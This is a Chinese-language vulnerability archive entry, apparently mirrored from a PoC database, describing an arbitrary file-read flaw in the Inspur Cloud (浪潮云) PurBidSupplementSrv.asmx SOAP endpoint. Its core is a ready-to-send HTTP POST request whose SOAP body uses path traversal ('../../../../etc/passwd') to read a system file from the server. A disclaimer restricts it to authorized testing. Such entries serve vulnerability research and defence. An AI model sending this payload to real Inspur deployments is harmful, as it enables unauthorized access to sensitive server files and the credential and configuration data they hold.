---
title: 浪潮云 /cwbase/service/cepp/PurBidSupplementSrv.asmx 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取,HW-2025
vendor: 浪潮
product: 浪潮云
published: '2025-07-08'
poc: Public
language: http
source: https://gobysec.net/updates#Inspur
biupoc_url: https://poc.biu.life/ti/3U_j0xaRhY7vXA010s0C5sVesLGWhxcByqSDo9iTg1qpPEJ3xkU00mFUGTm52pst_L9aBcV8qLPMT-q43spxesQEuq3YGORCOHXoaaF15yT1Hab09uN0v8rG0nmEg0Yg9Mn3Foc
references:
- https://github.com/kk12-30/2025hvv
- https://cn-sec.com/archives/4422496.html
- https://nosec.org/m/share/5891.html
- https://www.gm7.org/archives/32778
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
---

# 浪潮云 /cwbase/service/cepp/PurBidSupplementSrv.asmx 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3U_j0xaRhY7vXA010s0C5sVesLGWhxcByqSDo9iTg1qpPEJ3xkU00mFUGTm52pst_L9aBcV8qLPMT-q43spxesQEuq3YGORCOHXoaaF15yT1Hab09uN0v8rG0nmEg0Yg9Mn3Foc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取,HW-2025
- **影响产品**：浪潮云
- **收录日期**：2025-07-08
- **PoC 状态**：Public

## 描述

浪潮云的 /cwbase/service/cepp/PurBidSupplementSrv.asmx 接口存在文件读取漏洞，攻击者可以通过发送特制的 SOAP 请求读取服务器上的任意文件，可能导致敏感信息泄露。

## PoC

```http
POST /cwbase/service/cepp/PurBidSupplementSrv.asmx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 296
Content-Type: application/soap+xml; charset=utf-8
User-Agent: Mozilla/5.0 (Mac OS X 13_2) AppleWebKit/537.36 (KHTML, like Gecko) Edge/109.0 Safari/537.36

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:web="http://webservice.example.com/">
  <soapenv:Header/>
  <soapenv:Body>
    <web:GetFile>
      <web:FileName>../../../../etc/passwd</web:FileName>
    </web:GetFile>
  </soapenv:Body>
</soapenv:Envelope>
```

独立文件：[`pocs/2025/2025_浪潮云-cwbase-service-cepp-purbidsupplementsrv-asmx-文件读取漏洞.http`](../../pocs/2025/2025_浪潮云-cwbase-service-cepp-purbidsupplementsrv-asmx-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Inspur
- https://github.com/kk12-30/2025hvv
- https://cn-sec.com/archives/4422496.html
- https://nosec.org/m/share/5891.html
- https://www.gm7.org/archives/32778
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
